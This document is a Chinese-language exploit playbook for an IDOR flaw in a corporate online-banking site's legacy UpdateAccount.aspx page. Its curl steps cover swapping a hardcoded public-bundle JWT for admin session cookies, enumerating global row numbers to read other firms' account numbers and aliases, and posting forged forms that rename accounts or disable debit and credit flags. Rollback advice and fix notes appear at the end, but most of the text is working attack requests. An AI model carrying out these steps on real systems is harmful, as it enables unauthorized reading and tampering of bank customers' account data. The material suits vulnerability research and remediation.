# legacy UpdateAccount.aspx：PageLinkData 全局行号 → 跨企业账户配置读写

## 漏洞原理
企业网银 SPA（`/obe/`）与 legacy ASP.NET WebForms 管理端并存。管理端页面
`/Pages/Administration/UpdateAccount.aspx?PageLinkData=<n>` 用 `n` 直接查账户表全局自增行号，
**不按当前会话企业（CUIT/组织）过滤**；写操作也没有 CDA（二次确认/交易签名）。
`n` 与 CUIT 无耦合，因此任一企业的会话（甚至从公开 bundle 硬编码 JWT 换来的匿名 legacy 会话）
都能沿行号横移，读写全行所有企业的账户配置。

## 前置条件
1. `/obe/` SPA 公开可达，`/obe/api/usuarios/legacy-token` 存在。
2. 能从 `/obe/` 的公开 JS bundle 中提取一个硬编码 HS256 JWT（生产 token，`exp` 常写在十几年后）。
   也可用任意已登录企业账号替代该 JWT。
3. 零口令、零真实客户账号。

## Step 0 — 环境
```bash
# 有系统代理/Clash fake-ip 时必须绕开，否则拿到代理页会造成假 200
export HOST=empresas.example-bank.com
curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' "https://$HOST/obe/"
# Python: requests.Session().trust_env = False
```

## Step 1 — 用公开 JWT 换 legacy 管理会话
```bash
curl -sS --noproxy '*' -i "https://$HOST/obe/api/usuarios/legacy-token" \
  -H "Authorization: <PUBLIC_BUNDLE_JWT>" \
  -H 'Accept: application/json'
```
期望 200：
```json
{"cookies":["ASP.NET_SessionId=...","ICBOWebLogin=..."],"debeCambiarContrasenia":true}
```
注意：请求头是 `Authorization: <JWT>`，**不带 `Bearer ` 前缀**。
两个 cookie 必须同时带上，只带 `ASP.NET_SessionId` 会被打回登录页。

## Step 2 — 判据：读一个不属于自己的行号
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  "https://$HOST/Pages/Administration/UpdateAccount.aspx?PageLinkData=30692" -o row.html
grep -oE 'AccountCBU[^<]{0,60}|AccountAliasCbu[^<]{0,60}|AccountAlias[^<]{0,60}' row.html
```
成立判据（三条同时满足）：
- HTTP 200 且页面是账户编辑表单（含 `AccountCBU`、`DebitRadioButton`/`CreditRadioButton`）；
- `AccountAliasCbu` 的持有人名称**不是**当前会话所属企业；
- 该 CUIT/CBU 在会话企业的账户列表里查不到。

行号是连续分配的，抽样即能看出：取 20~30 个连号，200 且带 `AccountCBU` 的比例通常很高，
唯一 CBU 数与命中数一致（每条行号 = 一个真实账户）。

## Step 3 — 跨企业持久写（有无回显分水岭）
先 GET 一次同一行号，取出 `__VIEWSTATE` / `__EVENTVALIDATION`（每次提交前都要重新取），再 POST：

```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d '__EVENTTARGET=ctl00%24MainHolder%24linkButtonConfirmar' \
  -d '__EVENTARGUMENT=' \
  -d "__VIEWSTATE=$VIEWSTATE" \
  -d "__EVENTVALIDATION=$EVENTVALIDATION" \
  -d 'ctl00%24MainHolder%24AccountDetail%24AccountCBU=<页面回显的CBU>' \
  -d 'ctl00%24MainHolder%24AccountDetail%24DebitRadioButton=on' \
  -d 'ctl00%24MainHolder%24AccountDetail%24CreditRadioButton=on' \
  -d 'ctl00%24MainHolder%24AccountDetail%24AccountAlias=<原别名>%20SENTINEL' \
  "https://$HOST/Pages/Administration/UpdateAccount.aspx?PageLinkData=<行号>"
```
- 成立：200，正文 `La cuenta fue modificada correctamente`，**没有** CDA / 二次验证挑战。
- 随后 GET 复验 → `AccountAlias` 含 `SENTINEL`，证明写已落库，不是仅回显。

关闭出入账标志：同 POST **不带** `DebitRadioButton`（仅保留 `CreditRadioButton=on`），
GET 复验 `DebitRadioButton` 上无 `checked`。

## Step 4 — 必须回滚
把 `AccountAlias` 改回原值、`DebitRadioButton`/`CreditRadioButton` 都带上 on，再 GET 复验复原。
这是真实账务配置写面，未授权情况下只做最小标记+立即回滚。

## 影响面
- 只读即可批量测绘全行企业账户（别名常含企业名 → 直接泄客户名单与 CBU）。
- 写入可改名、可关闭他人 Débito/Crédito（停用出入账），持久生效且无审计提示。

## 负面/边界
- 同站 `ModifyUser.aspx` 改邮箱会触发 `CDA transaccional`，说明缺 CDA 是该写面的单点缺陷，
  **不要假设**其它 legacy 写接口（`UpdatePhoneNumber` 等）同样可绕过——逐页先做一次无害试写。
- 行号不是 UUID，枚举成本极低；但行号段可能分属不同机构/系统，命中率会波动。
- 若 POST 后 GET 读回未变：优先怀疑 `__VIEWSTATE`/`__EVENTVALIDATION` 过期、
  `__EVENTTARGET` 名称不符、或漏传 `AccountCBU`。

## 修复要点
`PageLinkData` 查询/更新必须按会话企业强制过滤；写操作加服务端 CDA；
legacy 端与 OBE 会话解耦并轮换公开 bundle 里的 JWT；对行号枚举加审计告警。